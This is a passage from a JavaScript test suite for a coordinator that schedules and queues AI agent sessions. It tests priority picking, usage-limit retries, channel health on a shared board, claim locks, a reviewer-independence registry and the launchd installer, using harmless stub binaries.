const sm_link = (n) => `https://github.com/your-org/ops/pull/${n}`;
const sm_fetch = (n) => sm_prs[n] ?? null;
ok('check-smoke: a merged site page change with no scenario is refused', /#1 changed what visitors see/.test(smokeRefusal([sm_link(1), 'https://archestack.com/jobs/'], sm_fetch) ?? ''));
ok('check-smoke: the scenario in a second PR of the run, a non-site change, an unreadable PR and no PR all pass',
  smokeRefusal([sm_link(1), sm_link(2)], sm_fetch) === null && smokeRefusal([sm_link(3)], sm_fetch) === null && smokeRefusal([sm_link(9)], sm_fetch) === null && smokeRefusal(['https://archestack.com/'], sm_fetch) === null);

// ---- token-cost and three items a session (the owner 2026-11-23) ----
const tc_lib = await import(join(Q, 'tick-lib.mjs'));
const tc_exp = readFileSync(join(ROOT, 'EXPECTATIONS.md'), 'utf8');
const tc_dig = tc_lib.expectationsFor('archestack-autopilot-20m', tc_exp);
ok('token-cost: a working routine gets the EXPECTATIONS digest (every E id, E7 whole, the conflict order), the graders the whole file',
  tc_dig.length < tc_exp.length / 2 && [...tc_exp.matchAll(/^## (E\d+) /gm)].every((m) => tc_dig.includes(`${m[1]} `)) && tc_dig.includes((/^## E7 [^\n]*\n([^\n]+)/m.exec(tc_exp) ?? [])[1] ?? 'E7 missing') && /Conflict order/.test(tc_dig)
  && tc_lib.expectationsFor('archestack-supervisor', tc_exp) === tc_exp && tc_lib.expectationsFor('archestack-scout', tc_exp) === tc_exp && tc_lib.expectationsFor('archestack-studio', '') === '');
ok('token-cost: a tick session starts without the auto-memory of the owner\'s notes (4.8k tokens of the first call)',
  tc_lib.ROUTINE_ENV.CLAUDE_CODE_DISABLE_AUTO_MEMORY === '1' && /\.\.\.ROUTINE_ENV, ARCHESTACK_ROUTINE/.test(readFileSync(join(Q, 'tick.mjs'), 'utf8')));

ok('token-cost: routines start with only the Playwright MCP server, the scout with none',
  JSON.stringify(tc_lib.mcpArgs('archestack-scout')) === '["--strict-mcp-config"]' && tc_lib.mcpArgs('archestack-autopilot-20m')[0] === '--strict-mcp-config'
  && Object.keys(JSON.parse(tc_lib.mcpArgs('archestack-autopilot-20m')[2]).mcpServers).join() === 'playwright' && /extra = mcpArgs\(routine\)/.test(readFileSync(join(Q, 'tick.mjs'), 'utf8')));
{
  // three reports from one session: each logs its own item's tokens and calls (the change since the last report) under <run>#2, #3
  const d = join(realpathSync(T), 'three'); const home = join(d, 'home'); const bin = join(d, 'bin'); const tp = join(home, '.claude/projects/p');
  for (const x of [join(d, 'shift-1/scripts'), bin, tp, join(d, 'locks/slot-1'), join(d, 'q')]) mkdirSync(x, { recursive: true });
  // a copy of scripts/ at a slot path: the gate reads the slot from its own path and runs quality.mjs next to itself (its Mac fallback is not on the CI box)
  cpSync(join(ROOT, 'scripts'), join(d, 'shift-1/scripts'), { recursive: true });
  for (const b of ['gh-archestack', 'pnpm']) { writeFileSync(join(bin, b), '#!/bin/sh\nexit 1\n'); chmodSync(join(bin, b), 0o755); }
  writeFileSync(join(d, 'locks/slot-1/run_id'), 'shift-s1@t\n');
  const turns = (n) => writeFileSync(join(tp, 'sid3.jsonl'), Array.from({ length: n }, (_, i) => JSON.stringify({ type: 'assistant', message: { id: `m${i}`, usage: { input_tokens: 10, cache_creation_input_tokens: 90, cache_read_input_tokens: 1000, output_tokens: 5 }, content: [{ type: 'tool_use', name: 'Bash', input: {} }] } })).join('\n') + '\n');
  const rep = (item) => spawnSync('bash', [join(d, 'shift-1/scripts/agent-team-gate.sh'), 'report', 'dev s1', item, 'found: a · did: b · Advanced: E2'], { encoding: 'utf8', env: { ...env, HOME: home, PATH: `${bin}:${process.env.PATH}`, CLAUDE_CODE_SESSION_ID: 'sid3', AGENT_TEAM_LOCKS: join(d, 'locks'), AGENT_TEAM_QUALITY: join(d, 'q'), AGENT_TEAM_RUNLOG: join(d, 'runlog.tsv'), GATE_TEST: '1' } });
  turns(3); rep('T-1'); turns(5); rep('T-2'); turns(9); rep('T-3');
  const rs = existsSync(join(d, 'q/runs.jsonl')) ? readFileSync(join(d, 'q/runs.jsonl'), 'utf8').trim().split('\n').map((l) => JSON.parse(l)) : [];
  ok('gate: three reports in one session log each item\'s own tokens and calls under run ids <run>, #2, #3',
    rs.map((r) => `${r.run_id} ${r.tokens?.in} ${r.calls}`).join('|') === 'shift-s1@t 300 3|shift-s1@t#2 200 2|shift-s1@t#3 400 4', rs.map((r) => `${r.run_id} ${r.tokens?.in} ${r.calls}`).join('|'));
}


// ---- the coordinator (the owner 2026-11-27): one model-free loop, a job queue, the shared board, the agent registry ----
cover('hqdb.mjs'); cover('queue.mjs'); cover('board.mjs'); cover('agents.mjs'); cover('coordinator.mjs'); cover('hq.mjs'); cover('install-coordinator.sh');
{
  const C = join(realpathSync(T), 'coord'); const bin = join(C, 'bin');
  for (const d of [bin, join(C, 'q'), join(C, 'locks'), join(C, 'tick/runs')]) mkdirSync(d, { recursive: true });
  // stubs first on the PATH: `claude` (a session that ends at once), `open` and `osascript` (no app, no notification from a test)
  writeFileSync(join(bin, 'claude'), '#!/bin/sh\necho "${STUB_CLAUDE_SAYS:-session ran}"\n');
  for (const b of ['open', 'osascript']) writeFileSync(join(bin, b), '#!/bin/sh\nexit 0\n');
  for (const b of ['claude', 'open', 'osascript']) chmodSync(join(bin, b), 0o755);
  const cenv = { ...env, TICK_NOW: new Date().toLocaleString('sv-SE').slice(0, 10) + ' 10:10', HQ_MAX_DAILY_SESSIONS: '10', HQ_DB: join(C, 'hq.db'), AGENT_TEAM_QUALITY: join(C, 'q'), AGENT_TEAM_LOCKS: join(C, 'locks'), TICK_STATE: join(C, 'tick'), AGENT_TEAM_RUNNER: join(C, 'runner'), PATH: `${bin}:${process.env.PATH}`, TICK_GATE: "printf '%s\\n' 'GO (0 of 3 slots taken)'" };
  // run a module snippet in a child: lib.mjs reads the state folders from the environment when it is imported
  const js = (code, extra = {}) => { const r = spawnSync('node', ['--input-type=module', '-e', `const Q = ${JSON.stringify(Q)};\n${code}`], { encoding: 'utf8', env: { ...cenv, ...extra }, timeout: 120000 }); return (r.stdout || '') + (r.status ? `\nEXIT ${r.status} ${r.stderr}` : ''); };
  const j = (code, extra) => { const o = js(code, extra); try { return JSON.parse(o.trim().split('\n').at(-1)); } catch { return { error: o.slice(-400) }; } };

  // queue: one job per routine, priority order, the shared usage limit
  const q1 = j(`const q = await import(Q + '/queue.mjs');
    const a = q.enqueue({ routine: 'r1', reason: 'slot 10:07', priority: 2 }, 1000); const b = q.enqueue({ routine: 'r1', reason: 'inbox: a new line from the owner', priority: 1 }, 2000);
    q.enqueue({ routine: 'r2', reason: 'slot 04:20', priority: 3 }, 500); q.enqueue({ routine: 'r3', reason: 'redo-severe R-1', priority: 0 }, 3000);
    const due = q.dueJobs(5000).map((x) => x.routine + ':' + x.priority + ':' + x.reason);
    q.begin(a, 'sess'); const back = q.finish(a, { limitUntil: 9e12 }); q.noteLimit(9e12, { kind: 'weekly' }); const shorter = q.noteLimit(8e12);
    console.log(JSON.stringify({ same: a === b, due, back, held: q.dueJobs(5000).some((x) => x.id === a), limit: q.limitUntil(5000), shorter, deaths: q.job(a).limit_deaths }));`, { HQ_DB: join(C, 'q1.db') });
  ok('queue: a second reason merges into the routine\'s queued job (one session, every reason) and the higher priority wins', q1.same === true && q1.due?.includes('r1:1:slot 10:07 + inbox: a new line from the owner'), JSON.stringify(q1));
  ok('queue: due jobs come by priority, then age (severe redo, the owner\'s line, slot work, research)', (q1.due ?? []).map((x) => x.split(':')[0]).join() === 'r3,r1,r2', JSON.stringify(q1.due));
  ok('queue: a job that ended on the usage limit goes back to the queue until the reset; the limit is one state for every routine', q1.back === 'queued' && q1.held === false && q1.limit === 9e12 && q1.shorter === false && q1.deaths === 1, JSON.stringify(q1));

  ok('coordinator: an agent moving a closed HUMAN-TASKS line to Done (dated "- [x] MM-DD ·", also ending in bỏ) is not an answer of the owner\'s; his bold idea ticked in place is',
    j(`const c = await import(Q + '/coordinator.mjs');
      console.log(JSON.stringify({ moved: c.docEvents('+++ b/HUMAN-TASKS.md\\n+- [x] 12-02 · Studio go-live 1/4\\n+- [x] 12-03 · N-9 bỏ'), owner: c.docEvents('+++ b/HUMAN-TASKS.md\\n+- [x] **11-27 · N-119 raise the stop**'), bo: c.docEvents('+++ b/HUMAN-TASKS.md\\n+- [ ] **11-20 · N-118 x** bỏ') }));`) .moved.length === 0, 'docEvents counted a done-line move as the owner answering');
  ok('coordinator: the owner ticks a bold idea or ends it with bỏ: both are answers',
    (() => { const r = j(`const c = await import(Q + '/coordinator.mjs');
      console.log(JSON.stringify({ owner: c.docEvents('+++ b/HUMAN-TASKS.md\\n+- [x] **11-27 · N-119 raise the stop**'), bo: c.docEvents('+++ b/HUMAN-TASKS.md\\n+- [ ] **11-20 · N-118 x** bỏ') }));`); return r.owner.length === 1 && r.bo.length === 1; })(), 'a real answer of the owner\'s was ignored');

  // coordinator: the routine table, the pick, batching, no percentage gate
  const co = j(`const c = await import(Q + '/coordinator.mjs'); const { readFileSync } = await import('node:fs');
    const rs = c.routinesFrom(readFileSync(Q + '/install-ticks.sh', 'utf8'));
    const J = (id, routine, priority, reason = 'slot', created = 0) => ({ id, routine, priority, reason, created_at: new Date(created).toISOString() });
    const p1 = c.pick([J(1, 'a', 0), J(2, 'a', 1), J(3, 'b', 2), J(4, 'c', 3)], [J(9, 'a', 2)], { max: 3, maxOf: (r) => (r === 'a' ? 2 : 1) });
    const p2 = c.pick([J(1, 'a', 3)], [], {});
    const now = 10 * 3600e3; const g = (reason, ageMin) => c.gathering(J(1, 's', 2, reason, now - ageMin * 60e3), now);
    const six = Array.from({ length: c.QA_BATCH }, (_, i) => 'qa r' + i).join(' + ');
    console.log(JSON.stringify({ ids: rs.map((r) => r.id + ':' + r.max).join(), p1s: p1.start.map((x) => x.id), p1d: p1.deferred.map((x) => x.job.id + ' ' + x.why), p2: p2.start.length,
      hold: g('qa r1 + qa r2', 5), full: g(six, 5), old: g('qa r1', c.QA_HOLD_MIN + 1), mixed: g('qa r1 + slot 07:50', 5), shift: g('inbox: a new line from the owner', 0),
      text: c.jobText(J(7, 's', 2, 'qa shift-s1@2026-11-27T1709 + slot 07:50')), plain: c.jobText(J(8, 'a', 1, 'redo R-2')),
      redo: c.openRedo([{ op: 'open', id: 'R-1', to: 'shift', severe: true }, { op: 'open', id: 'R-2', to: 'shift' }, { op: 'done', id: 'R-2' }, { op: 'open', id: 'R-3', to: 'supervisor' }, { op: 'open', id: 'R-4', to: 'shift' }, { op: 'done', id: 'R-4' }, { op: 'bump', id: 'R-4', round: 2 }]),
      docs: c.docEvents('+++ b/agent-team/inbox.md\\n+- [ ] 2026-11-27 fix the header\\n- [x] old\\n+++ b/HUMAN-TASKS.md\\n+- [x] idea 4\\n+++ b/TASKS.md\\n+- [ ] T-1'), none: c.docEvents('+++ b/agent-team/inbox.md\\n+- [x] done line'), loopMs: c.LOOP_MS }));`);
  ok('coordinator: the routine table is install-ticks.sh (four routines, each with its own cap)', co.ids === 'archestack-autopilot-20m:3,archestack-supervisor:1,archestack-scout:1,archestack-studio:1', JSON.stringify(co));
  ok('coordinator: starts by priority, a routine within its own cap, all within the session cap; the rest wait with the reason', JSON.stringify(co.p1s) === '[1,3]' && /^2 2 of its 2/.test(co.p1d?.[0] ?? '') && /^4 3 sessions already running/.test(co.p1d?.[1] ?? ''), JSON.stringify(co));
  const coSrc = readFileSync(join(Q, 'coordinator.mjs'), 'utf8'); const gateSrc = readFileSync(join(ROOT, 'scripts/agent-team-gate.sh'), 'utf8');
  ok('coordinator: no token-budget percentage gate: research starts on an empty board, the pick takes no budget, the gate and the Studio prompt hold no seat percentage',
    co.p2 === 1 && !/maxPriority|headroom|budget\.mjs/.test(coSrc) && !/ROLE_SCAN_MAX_5H=|-ge "\$\{ROLE_SCAN/.test(gateSrc) && !/under 80% \(5 h\)/.test(readFileSync(join(ROOT, 'agent-team/routines/archestack-studio.md'), 'utf8')), JSON.stringify(co.p2));
  ok('coordinator: QA-only work gathers into one session (held under the batch, started at the batch, after the hold, or with a slot of the reviewer); a shift job never gathers',
    /gathering a batch/.test(co.hold ?? '') && co.full === null && co.old === null && co.mixed === null && co.shift === null, JSON.stringify(co));
  ok('coordinator: a session started for QA is told to grade only; other jobs are not', /Grade only/.test(co.text ?? '') && /job #7, priority 2/.test(co.text ?? '') && !/Grade only/.test(co.plain ?? ''), JSON.stringify(co.text));
  ok('coordinator: events with no model: open redo items for the shifts (a bumped one is owed again), a new inbox line, a new answer of the owner\'s',
    (co.redo ?? []).map((r) => `${r.id}${r.severe ? '!' : ''}${r.round}`).join() === 'R-1!1,R-42' && JSON.stringify(co.docs) === JSON.stringify(['inbox: a new line from the owner', 'answer: the owner answered in HUMAN-TASKS.md']) && co.none?.length === 0, JSON.stringify(co));
  ok('coordinator: ticks every 30 s and never calls a model itself', co.loopMs === 30000 && !/['"`]claude['"`]|anthropic|messages\.create/i.test(coSrc), 'a model call or a slower loop in coordinator.mjs');

  // the loop: goes on after a failed tick, exits when its code changed
  const lp = j(`const c = await import(Q + '/coordinator.mjs'); let n = 0; let s = 'a';
    const a = await c.loop({ ticks: 3, tick: async () => { n++; if (n === 2) throw new Error('boom'); }, stamp: () => 'same', sleep: async () => {} });
    const b = await c.loop({ ticks: 5, tick: async () => { n++; s = 'b'; }, stamp: () => s, sleep: async () => {} });
    console.log(JSON.stringify({ a, b, n, stamp: c.codeStamp().includes('coordinator.mjs:') }));`);
  ok('coordinator loop: a failed tick does not stop it; changed code ends it so launchd loads the merged code', lp.a === 'done' && lp.b === 'restart' && lp.n === 4 && lp.stamp === true, JSON.stringify(lp));

  // board: channel health, stale context, the claims mirror, findings
  mkdirSync(join(C, 'locks/claim-T-900'), { recursive: true }); writeFileSync(join(C, 'locks/claim-T-900/note'), '10:07 fixing the header\n'); writeFileSync(join(C, 'locks/claim-T-900/slot'), '2\n');
  mkdirSync(join(C, 'locks/slot-2'), { recursive: true }); writeFileSync(join(C, 'locks/slot-2/run_id'), 'shift-s2@t\n');
  const bd = j(`const b = await import(Q + '/board.mjs'); const now = Date.parse('2026-11-27T10:00:00Z'); const min = 60e3;
    b.note('github', { ok: true }, now - 5 * min); b.note('git', { ok: true }, now - 50 * min); b.note('runners', { ok: true }, now - 200 * min);
    b.note('runners', { ok: false, error: 'offline: build-box' }, now - 40 * min); b.note('runners', { ok: false, error: 'offline: build-box' }, now - 10 * min);
    await b.tracked('refresh', async () => { throw new Error('gh timed out'); }).catch(() => {}); const ok2 = await b.tracked('board', async () => ({ pushed: true }));
    const h = Object.fromEntries(b.sourceHealth(now).map((s) => [s.name, s.state])); const down1 = b.newlyDown(now).map((s) => s.name); const down2 = b.newlyDown(now).length;
    const claims = b.mirrorClaims(undefined, Date.now()); const s = b.snapshot(now);
    const J = (id, routine, mins, note = 'done') => ({ id, routine, started_at: new Date(0).toISOString(), ended_at: new Date(mins * min).toISOString(), note });
    const f = b.findings({ beat: now - 10 * min, limitUntil: now + min, queued: [{ id: 5, routine: 'x', priority: 2, created_at: new Date(now - 7 * 3600e3).toISOString() }], deferred: { 5: '4 sessions already running' },
      finished: [J(1, 't', 2), J(2, 't', 3), J(3, 't', 1), J(4, 't', 2), J(5, 't', 60), J(6, 'k', 170, 'killed'), J(7, 'k', 170, 'killed')] }, now).map((x) => x.kind + ' ' + x.key);
    console.log(JSON.stringify({ h, down1, down2, ok2, claims, slots: s.slots, digest: b.digest(s), kinds: s.findings.map((x) => x.kind + ' ' + x.key), f, fresh: b.findings({ beat: now - 1000 }, now).length }));`, { HQ_DB: join(C, 'board.db') });
  ok('board: each channel has its state in the database (ok, stale past its max age, failing with the error)', bd.h?.github === 'ok' && bd.h?.git === 'stale' && bd.h?.runners === 'failing' && bd.h?.refresh === 'failing' && bd.h?.board === 'ok' && bd.ok2?.pushed === true, JSON.stringify(bd.h));
  ok('board: a channel failing for 30 min is alerted once per incident', JSON.stringify(bd.down1) === '["runners"]' && bd.down2 === 0, JSON.stringify(bd));
  ok('board: the digest every session reads calls out stale context by channel', /^STALE CONTEXT: /.test(bd.digest?.[0] ?? '') && /git \(stale, last good 50 min ago/.test(bd.digest[0]) && /runners \(failing/.test(bd.digest[0]) && /Do not treat "nothing new"/.test(bd.digest[0]), JSON.stringify(bd.digest));
  ok('board: the gate\'s claims and running slots are mirrored into the database with owner and note', bd.claims?.[0]?.key === 'T-900' && bd.claims[0].owner === 'shift-2' && bd.claims[0].what === 'fixing the header' && bd.slots?.[0]?.run_id === 'shift-s2@t', JSON.stringify(bd.claims));
  ok('board: findings name a stopped coordinator, a usage limit, killed sessions, starved work and tiny sessions', ['COORDINATOR beat', 'LIMIT usage-limit', 'FAILING k', 'STARVED job#5', 'TINY t'].every((k) => (bd.f ?? []).includes(k)) && bd.fresh === 0 && (bd.kinds ?? []).includes('SOURCE runners'), JSON.stringify(bd.f));
  {
    // claims: the gate refuses a second owner (the atomic lock), and `hq claim` goes through the same gate
    const g = (args) => spawnSync('bash', [join(ROOT, 'scripts/agent-team-gate.sh'), ...args], { encoding: 'utf8', env: { ...cenv, GATE_TEST: '1', HQ_DB: join(C, 'claims.db') } }).stdout;
    const first = g(['claim', 'T-901', 'first owner']); const second = g(['claim', 'T-901', 'second owner']);
    const viaHq = spawnSync('node', [join(Q, 'hq.mjs'), 'claim', 'T-901'], { encoding: 'utf8', env: { ...cenv, GATE_TEST: '1', HQ_DB: join(C, 'claims.db') } });
    const list = spawnSync('node', [join(Q, 'hq.mjs'), 'claims'], { encoding: 'utf8', env: { ...cenv, HQ_DB: join(C, 'claims.db') } }).stdout;
    ok('claims: one owner per key: the second claim is TAKEN with the holder\'s note, also through `hq claim`, and `hq claims` lists it', /^CLAIMED T-901/.test(first) && /^TAKEN T-901: .*first owner/.test(second) && viaHq.status === 1 && /^TAKEN T-901/.test(viaHq.stdout) && /claim T-901 by .*first owner/.test(list), `${first}|${second}|${viaHq.stdout}|${list}`);
  }

  // agents: the registry by stage and the independence rule
  const A = await import(join(Q, 'agents.mjs'));
  const routineIds = [...readFileSync(join(Q, 'install-ticks.sh'), 'utf8').matchAll(/^install_tick ([a-z0-9-]+) /gm)].map((m) => m[1]);
  ok('agents: the registry is independent and every routine has a stage and a reviewer', A.violations(A.AGENTS, routineIds).length === 0 && routineIds.length === 4 && A.STAGES.every((s) => A.AGENTS.some((a) => a.stage === s.id)), A.violations(A.AGENTS, routineIds).join('; '));
  const bad = (edit) => A.violations(A.AGENTS.map((a) => ({ ...a, ...(edit[a.id] ?? {}) })), [...routineIds, 'archestack-new']).join('; ');
  ok('agents: refused: self-review, a builder grading, a reviewer checked by the agents it grades, a routine with no entry',
    /archestack-autopilot-20m reviews itself/.test(bad({ 'archestack-autopilot-20m': { reviewedBy: 'archestack-autopilot-20m' } })) && /reviewer archestack-studio is a builder/.test(bad({ 'archestack-autopilot-20m': { reviewedBy: 'archestack-studio' } }))
    && /archestack-supervisor: a reviewer is checked from outside/.test(bad({ 'archestack-supervisor': { reviewedBy: 'archestack-autopilot-20m' } })) && /archestack-new: a routine with no registry entry/.test(bad({})), bad({}));
  let threw = false; try { A.assertIndependent(A.AGENTS, ['nobody']); } catch { threw = true; }
  const ho = A.qaHandoff([{ agent: 'archestack-autopilot-20m', run_id: 'shift-s1@t', result: 'done' }, { agent: 'archestack-autopilot-20m', run_id: 'shift-s1@t#2', result: 'done' }, { agent: 'archestack-studio', run_id: 'shift@u', result: 'done' },
    { agent: 'archestack-autopilot-20m', run_id: 'shift-s2@v', result: 'no-change' }, { agent: 'archestack-supervisor', run_id: 'supervisor@w', result: 'done' }]);
  ok('agents: a finished builder run is handed to a different agent, once per session; no-change runs and the reviewer\'s own runs are not; the coordinator refuses to dispatch a broken registry',
    threw && JSON.stringify(ho) === JSON.stringify([{ routine: 'archestack-supervisor', reason: 'qa shift-s1@t' }, { routine: 'archestack-supervisor', reason: 'qa shift@u' }]) && /assertIndependent\(undefined, routines/.test(coSrc), JSON.stringify(ho));
  const fl = A.flow({ at: 'now', running: [{ id: 3, routine: 'archestack-autopilot-20m', reason: 'slot 10:07', priority: 2, started_at: 't' }], queued: [{ id: 4, routine: 'archestack-supervisor', reason: 'qa a + qa b', priority: 2, created_at: 't' }], deferred: { 4: 'gathering a batch' }, sources: [{ name: 'git', state: 'stale', ageMin: 50 }], claims: [], runs: [], findings: [] });
  ok('agents: the flow shows each stage, who reviews whom, what runs, what waits and why, and the runs awaiting QA', fl.stages.length === A.STAGES.length && fl.stages.find((s) => s.id === 'build').agents[0].state === 'running' && fl.stages.find((s) => s.id === 'qa').agents.find((a) => a.id === 'archestack-supervisor').job.waits === 'gathering a batch' && fl.awaitingQa === 2 && fl.channels[0].state === 'stale' && fl.violations.length === 0);

  // tick.mjs under the coordinator: --plan starts nothing, --job starts through the gate
  const tk = (argv, extra = {}) => spawnSync('node', [join(Q, 'tick.mjs'), 'archestack-autopilot-20m', ...SHIFT_ARGS, ...argv], { encoding: 'utf8', env: { ...cenv, TICK_STATE: join(C, 'tick2'), TICK_NOW: '2026-11-27 10:08', ...extra } }).stdout;
  const pl = tk(['--plan', '--dry']);
  ok('tick --plan: reports the due slot and the running count as one PLAN line and starts nothing', /^PLAN \{/.test(pl) && JSON.parse(pl.slice(5)).slot === '2026-11-27 10:07' && JSON.parse(pl.slice(5)).max === 1 && !/would start/.test(pl), pl);
  ok('tick --job: no slot is needed; the gate still decides (GO starts, IDLE and STOP never start a model)', /^would start archestack-autopilot-20m: slot job#7/.test(tk(['--job', '7', '--reason', 'redo R-1', '--dry'], { TICK_NOW: '2026-11-27 10:20' }))
    && /^would gate/.test(tk(['--job', '7', '--reason', 'x', '--dry'], { TICK_GATE: "printf '%s\\n' 'STOP: STOP file'" })) && /^PAUSED /.test(tk(['--job', '7', '--dry'], { HQ_PAUSED: 'true' })));
  ok('tick-lib: a job\'s reason reaches the session inside the scheduled-task wrapper; a slot run has no JOB section', lib.buildPrompt('archestack-supervisor', 'f', 'body', 'JOBS 1', '', 'job #7: qa shift-s1@t\nGrade only').includes('JOB (why the coordinator started this session') && lib.buildPrompt('archestack-supervisor', 'f', 'body', 'JOBS 1', '', 'job #7').trim().endsWith('</scheduled-task>') && !lib.buildPrompt('archestack-supervisor', 'f', 'body', 'JOBS 1').includes('JOB ('));

  // end to end on a throwaway state: slot -> job -> session -> finished -> QA handed to the reviewer; then a usage limit stops every start
  const tstate = (r) => join(C, 'tick', `${r}.json`);
  for (const r of routineIds) writeFileSync(tstate(r), JSON.stringify({ runs: [], slots: [], watchdogAt: new Date().toISOString() })); // the watchdog reads the real repo: not in a test
  writeFileSync(join(C, 'q/health-probe.jsonl'), `${JSON.stringify({ at: new Date().toISOString(), ok: true, failing: [] })}\n`); // fresh: the probe does not run
  const once = `const c = await import(Q + '/coordinator.mjs'); const q = await import(Q + '/queue.mjs'); const b = await import(Q + '/board.mjs');
    const r = await c.dispatch({}); const s = b.snapshot();
    console.log(JSON.stringify({ started: r.started.map((x) => x.routine), running: s.running.map((x) => x.routine + ':' + x.reason), queued: s.queued.map((x) => x.routine + ':' + x.reason + ':' + (s.deferred[x.id] ?? '')), done: q.jobs('done').map((x) => x.routine + ':' + x.note), limit: q.limitUntil(), beat: s.beat !== null, site: s.sources.find((x) => x.name === 'site')?.state }));`;
  const hhmm = new Date().toLocaleString('sv-SE').slice(11, 16); const today = new Date().toLocaleString('sv-SE').slice(0, 10);
  // every routine but the shift already used today's slots: only the shift's slot is due
  for (const r of routineIds.slice(1)) writeFileSync(tstate(r), JSON.stringify({ runs: [], slots: Array.from({ length: 24 * 60 }, (_, i) => `${today} ${String(Math.floor(i / 60)).padStart(2, '0')}:${String(i % 60).padStart(2, '0')}`).filter((k) => /:(20|45|50)$/.test(k)), watchdogAt: new Date().toISOString() }));
  // the owner 2026-11-29: a shift starts for named work only, so the e2e names one (an open redo item); its clock slot owes no job. An empty
  // repo root keeps the work read (TASKS.md high rows) off the real repo.
  const eroot = join(C, 'root'); mkdirSync(eroot, { recursive: true }); cenv.ARCHESTACK_EFF_ROOT = eroot;
  writeFileSync(join(C, 'q/redo.jsonl'), `${JSON.stringify({ op: 'open', id: 'R-20261127-1', to: 'shift', sig: 'x', kind: 'y', found: 'drain', at: new Date().toISOString() })}\n`);
  const e1 = hhmm >= '00:07' ? j(once) : { skip: true };
  if (!e1.skip) {
    ok('coordinator e2e: named work (an open redo item) becomes a job and a session starts through the tick (its gate said GO), recorded as running with its session; the shift\'s due clock slot owes no job', JSON.stringify(e1.started) === '["archestack-autopilot-20m"]' && /^archestack-autopilot-20m:redo R-20261127-1 @hq$/.test(e1.running?.[0] ?? '') && e1.beat === true && e1.site === 'ok', JSON.stringify(e1));
    const st1 = JSON.parse(readFileSync(tstate('archestack-autopilot-20m'), 'utf8')).runs.at(-1);
    ok('coordinator e2e: the session was told its job and the tick recorded it', typeof st1?.job === 'number' && existsSync(st1.log), JSON.stringify(st1));
    // the builder reports two items of one session; the stub session has ended
    writeFileSync(join(C, 'q/runs.jsonl'), [1, 2].map((n) => JSON.stringify({ at: new Date(Date.now() + n).toISOString(), run_id: `shift-s1@t${n > 1 ? '#2' : ''}`, routine: 'shift', who: 'dev s1', item: `T-${n}`, did: 'found: a · did: b · Advanced: E2', result: 'done' })).join('\n') + '\n');
    spawnSync('sleep', ['1']);
    const e2 = j(once);
    ok('coordinator e2e: the ended session closes its job, and its finished run is handed to the reviewer as one QA job that gathers (no session for one small hand-over)',
      (e2.done ?? []).includes('archestack-autopilot-20m:done') && e2.running?.length === 0 && /^archestack-supervisor:qa shift-s1@t:gathering a batch/.test(e2.queued?.[0] ?? '') && e2.queued.length === 1, JSON.stringify(e2));
    const stat = spawnSync('node', [join(Q, 'hq.mjs'), 'status'], { encoding: 'utf8', env: cenv }).stdout;
    ok('hq status: one command shows the coordinator, what needs attention, running, queued with why it waits, claims, channels and the last runs',
      ['Coordinator: last tick', 'Needs attention', 'Running (0)', 'Queued (1)', 'waits: gathering a batch', 'Slots and claims', 'T-900 by shift-2', 'Channels', 'site: ok', 'Last run of each agent', 'archestack-autopilot-20m (2)'].every((x) => stat.includes(x)), stat.slice(0, 900));
    const flowOut = spawnSync('node', [join(Q, 'hq.mjs'), 'flow'], { encoding: 'utf8', env: cenv }).stdout;
    ok('hq flow: the stages with their agents and the run awaiting QA', /Independent QA:/.test(flowOut) && /archestack-supervisor \[reviewer, sonnet\] queued · reviewed by owner · job #\d+: qa shift-s1@t \(waits: gathering/.test(flowOut) && /Awaiting QA: 1/.test(flowOut), flowOut.slice(0, 600));
    // a session that only prints the seat's limit message: the job goes back to the queue and nothing else starts until the reset
    const e3 = j(`const q0 = await import(Q + '/queue.mjs'); q0.enqueue({ routine: 'archestack-autopilot-20m', reason: 'redo R-9', priority: 1 }); ${once}`, { TICK_NOW: today + ' 12:00', STUB_CLAUDE_SAYS: "You've hit your weekly limit · resets 11pm (Asia/Saigon)" });
    spawnSync('sleep', ['1']);
    const e4 = j(`const q0 = await import(Q + '/queue.mjs'); q0.enqueue({ routine: 'archestack-studio', reason: 'slot 10:45', priority: 2 }); ${once}`);
    {
      // the gate's answers FULL and "STOP seat limit" keep the job owed instead of dropping it
      const keep = (gate) => j(`const q0 = await import(Q + '/queue.mjs'); const c = await import(Q + '/coordinator.mjs'); const id = q0.enqueue({ routine: 'archestack-autopilot-20m', reason: 'inbox: a new line from the owner', priority: 1 });
        await c.dispatch({}); const x = q0.job(id); console.log(JSON.stringify({ status: x.status, note: x.note, later: Date.parse(x.not_before ?? 0) > Date.now(), limit: q0.limitUntil() > Date.now() }));`, { HQ_DB: join(C, `keep-${gate.length}.db`), TICK_GATE: `printf '%s\\n' '${gate}'` });
      const kf = keep('FULL (3 shifts running, ages 5,9,30 min)'); const ks = keep('STOP seat limit: weekly limit hit, resets 2099-01-01T02:00Z (no session started)');
      ok('coordinator: a job the gate answers FULL stays owed and is tried again; a seat limit the gate reads stops every routine until the reset',
        kf.status === 'queued' && kf.later === true && /slots are full/.test(kf.note ?? '') && kf.limit === false && ks.status === 'queued' && ks.limit === true && /usage limit, retry after 2099/.test(ks.note ?? ''), JSON.stringify([kf, ks]));
    }
    ok('coordinator e2e: a session that ends on the usage limit is queued again for after the reset, and no routine starts while the limit holds (the real limit, not a budget share)',
      JSON.stringify(e3.started) === '["archestack-autopilot-20m"]' && e4.limit > Date.now() && e4.started.length === 0 && e4.running.length === 0 && (e4.queued ?? []).some((x) => /^archestack-autopilot-20m:redo R-9:usage limit, retry after/.test(x)) && (e4.queued ?? []).some((x) => /^archestack-studio:slot 10:45:usage limit until/.test(x)), JSON.stringify(e4).slice(0, 290));
    const dg = spawnSync('node', [join(Q, 'hq.mjs'), 'digest'], { encoding: 'utf8', env: cenv }).stdout;
    ok('digest: every session is told the usage limit and what is queued', /Queued: /.test(dg) && /usage limit until/.test(dg), dg);
  }
  // the installer: one always-on job, the old ticks retired, and the rollback boots it out
  const ic = readFileSync(join(Q, 'install-coordinator.sh'), 'utf8'); const pr = spawnSync('bash', [join(Q, 'install-coordinator.sh'), '--print'], { encoding: 'utf8' }).stdout;
  ok('install-coordinator.sh: valid bash; one KeepAlive LaunchAgent running coordinator.mjs --loop; the per-routine ticks are booted out; install-ticks.sh (the rollback) boots the coordinator out',
    spawnSync('bash', ['-n', join(Q, 'install-coordinator.sh')]).status === 0 && /<key>KeepAlive<\/key><true\/>/.test(pr) && /coordinator\.mjs<\/string><string>--loop/.test(pr) && /com\\\.archestack\\\.tick/.test(ic) && /bootout "gui\/\$\(id -u\)\/com\.archestack\.coordinator"/.test(readFileSync(join(Q, 'install-ticks.sh'), 'utf8')), pr.slice(0, 200));
